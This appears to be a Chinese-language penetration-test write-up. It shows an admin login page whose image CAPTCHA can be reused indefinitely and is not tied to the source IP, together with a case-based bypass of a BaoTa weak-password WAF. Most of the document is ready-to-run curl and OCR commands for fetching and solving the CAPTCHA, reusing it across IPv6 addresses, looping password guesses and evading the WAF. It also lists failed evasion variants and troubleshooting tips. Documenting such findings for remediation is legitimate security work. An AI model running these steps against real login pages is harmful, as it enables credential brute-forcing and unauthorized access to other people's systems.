# 后台 /admin/login.php 图形验证码提交后不作废、不绑定源地址 → 一次 OCR = 无限次在线口令尝试（附宝塔弱密码 WAF 大小写绕过）

## 一句话

`/admin/login.php` 的 4 位图形验证码**提交后不作废，也不绑定源地址**：同一 `PHPSESSID` + 同一 `code` 可跨请求、跨 `/64` 无限次复用（实测同一 code 连发 4 次仍返回「用户名或密码不正确！」而非「验证码错误！」）；叠加该入口**无任何失败锁定/限速**（8 次进到口令层零 429），一次 OCR 成功即等于零成本无限次在线口令尝试。附带：其前置宝塔弱密码 WAF 规则**大小写敏感**，`user=Admin` 即完全绕过。

## 前置条件

- 零账号、零 Cookie；
- `curl` 8.x（需支持 `-6 --interface`）+ 一个可自由配址的 IPv6 前缀（若要验证"不绑源地址"）；
- `ddddocr` 1.6.1 或任意 4 字符 OCR；
- **必须 `--noproxy '*'` 直连**（走平台/本机代理会改写响应、破坏会话 = 全阴性假结论）；
- 串行，间隔 ≥3s；口令尝试严格限制在"明显错误 + 常见弱凭据"范围（本实例 11 组，全阴）。

## 复现步骤

### S0 取图（每图独立会话）

```bash
T='https://<host>'
curl -sS -k --noproxy '*' -c jar.txt -D hdr.txt -o cap1.png \
  "$T/admin/code.php?r=$(date +%s%N)"
```

判据：`Content-Type: image/png`、PNG 130x50 8-bit RGB、`Set-Cookie: PHPSESSID=...`（验证码与会话绑定）。

### S1 OCR + 首次提交（确认"过了验证码"）

```bash
python3 -c "import ddddocr;print(ddddocr.DdddOcr(show_ad=False).classification(open('cap1.png','rb').read()))"
# → 4 字符，例：7yzb

T='https://<host>'; CODE='7yzb'
curl -sS -k --noproxy '*' -b jar.txt -c jar.txt -X POST "$T/admin/login.php" \
  -H 'Content-Type: application/x-www-form-urlencoded' \
  --data-urlencode 'user=admin' --data-urlencode 'pass=zz_probe_wrong' \
  --data-urlencode "code=$CODE" -o r1.txt -w '%{http_code} %{size_download}\n'
```

判据（两种可区分形态，字数不同不是兜底）：

| 响应 | 含义 |
|---|---|
| `200 / 1208B` + `alert('用户名或密码不正确！')` | 验证码**已过**，进入口令判定 |
| `200 / 1196B` + `alert('验证码错误！')` | OCR 错 / 码不匹配 |

⇒ 12B 差 + 文案不同 = 二分明确；**必须先拿到第一种形态，后面才有意义**。

### S2 核心判据：同一 code 重复使用

```bash
for P in zz_probe_wrong2 admin888 admin; do
  curl -sS -k --noproxy '*' -b jar.txt \
    -X POST "$T/admin/login.php" \
    -H 'Content-Type: application/x-www-form-urlencoded' \
    --data-urlencode 'user=admin' --data-urlencode "pass=$P" \
    --data-urlencode "code=$CODE" -o "r_$P.txt" -w "$P %{http_code} %{size_download}\n"
done
```

判据：**仍为 `200 / 1208B` + 「用户名或密码不正确！」**（而不是「验证码错误！」）⇒ 验证码提交后**不作废**。

### S3 跨源复用（证明不绑源地址）

```bash
curl -sS -k -6 --interface 2a01:e5c0:290e:12:aaaa::7 --noproxy '*' \
  -b jar.txt -X POST "$T/admin/login.php" \
  -H 'Content-Type: application/x-www-form-urlencoded' \
  --data-urlencode 'user=admin' --data-urlencode 'pass=admin888' \
  --data-urlencode "code=$CODE" -o r6.txt -w '%{http_code} %{size_download}\n'
```

判据：换一个不同的 `/64` 后**同一 code 仍被接受** ⇒ 验证码既不绑会话状态刷新，也不绑源地址。

### S4 无失败锁定

跨 4 个不同 `/64` 累计 8 次真实到达口令层，检查是否出现：429、`Retry-After`、「失败过多」、锁定文案、验证码被强制刷新。

判据：**全部 `200 / 1208B`「用户名或密码不正确！」、零 429、零锁定文案** ⇒ 该入口不存在按 IP 的失败计数门槛。

> ⚠️ 这是**本例的实现特征，不是通性**：同产品族的另一实现（见"差别判据"）验证码一次性 + 5 次即锁 70–90s。结论必须落到具体实例，不要跨站套用。

### S5 附带：宝塔弱密码 WAF 大小写绕过

```bash
# 小写弱口令组合 → 被 WAF 拦
curl -sS -k --noproxy '*' -b jar.txt -X POST "$T/admin/login.php" \
  -H 'Content-Type: application/x-www-form-urlencoded' \
  --data 'user=admin&pass=admin&code=7yzb' -o waf.txt -w '%{http_code} %{size_download}\n'
# → 403 / 2240B，正文 title「网站防火墙」「您的登录所使用的密码为弱密码,拒绝访问」

# 仅把用户名首字母大写 → 完全绕过
curl -sS -k --noproxy '*' -b jar.txt -X POST "$T/admin/login.php" \
  -H 'Content-Type: application/x-www-form-urlencoded' \
  --data 'user=Admin&pass=admin&code=7yzb' -o byp.txt -w '%{http_code} %{size_download}\n'
# → 200 / 1208B 正常口令判定
```

已实测**无效**的四种变形（不要浪费时间）：URL 编码 `%61dmin`、`charset=UTF-8`、`multipart`、`Transfer-Encoding: chunked` —— 全部仍 `403/2240`。
**唯一有效的是值大小写变形**（规则对 `admin` 字面大小写敏感）。

## 判据清单

1. `code.php` 返回 `image/png` 130x50 + `Set-Cookie: PHPSESSID`（会话绑定）；
2. OCR 结果被接受 → `200/1208B` + 「用户名或密码不正确！」；OCR 失败 → `200/1196B` + 「验证码错误！」（两形态可区分，证明是服务端真校验）；
3. **同一 PHPSESSID + 同一 code 重复提交 ≥4 次仍被判为口令错误**（不是验证码错误）⇒ 验证码不作废；
4. 换不同 `/64` 后同一 code 仍被接受 ⇒ 不绑源地址；
5. 累计 8 次到口令层，无 429 / 无锁定 / 无强制换码 ⇒ 无失败限速；
6. 弱口令 WAF：小写 `admin` 触发 403/2240「网站防火墙」，`Admin` 即 200/1208 ⇒ 规则大小写敏感。

## 差别判据（同产品族的关键分叉，先测再定性）

| 观察 | 结论 |
|---|---|
| 同一 code 第 2 次即回「验证码错误！」 | 验证码**一次性**；一次 OCR 只能换一次口令尝试 → 防护基本有效 |
| 同一 code 可复用 N 次 | **本条**：一次 OCR = N 次尝试，验证码等同失效 |
| 5 次失败后出现锁定文案 / 70–90s 不可登 | 存在账号或 IP 级锁定，需再测锁定键（IP / 账号 / 会话） |
| 8 次零锁定 | 无失败计数门槛（本条实例） |

## 失败时的常见原因

| 现象 | 原因 / 处置 |
|---|---|
| 每次都是「验证码错误！」 | 没带上一步的 `PHPSESSID`（`-c/-b` 必须成对）；或图片与 code 不同源 |
| OCR 一直在 1196B | 4 字符易混淆（0/O、1/l）；可放大图片或多次采样，但**别指望 100%** |
| 换了 IP 就「验证码错误」 | 该实例**绑源地址**；按本条判据就不成立，别硬写结论 |
| 走代理后全阴 | mitm 改写图片/Cookie；必须 `--noproxy '*'` 直连 |
| 弱口令 403 但 `Admin` 也 403 | 该站 WAF 规则不是大小写敏感型；换 `aDmin`/`ADMIN` 或改用 URI/参数形态，别假设通用 |
| 把 `403/2240 网站防火墙` 当"账号不存在" | 那是 WAF 拦截页，与业务判定无关 |

## 影响边界（本实例如实）

- 坐实：验证码可反复复用（同码 4 次均被接受）+ 不绑源地址（跨 `/64` 仍接受）+ 无失败锁定（8 次零 429）+ 弱口令 WAF 可大小写绕过。
- 未坐实：11 组"明显错误 / 常见弱凭据"（`admin/admin888`、`admin/Admin@123`、`root/root`、`admin/<站点>@2026`、`Admin/admin` 等）**全部阴性**；未命中任何账号、未取得后台会话、未执行写操作、未读取任何订单。
- 价值定位：这是一条**"验证码等于没挂"的可复现判据**，把"需 OCR 才能爆破"降级为"一次 OCR 换无限次"；但**不等于已获得后台**，别在报告里把防护缺失写成入侵成功。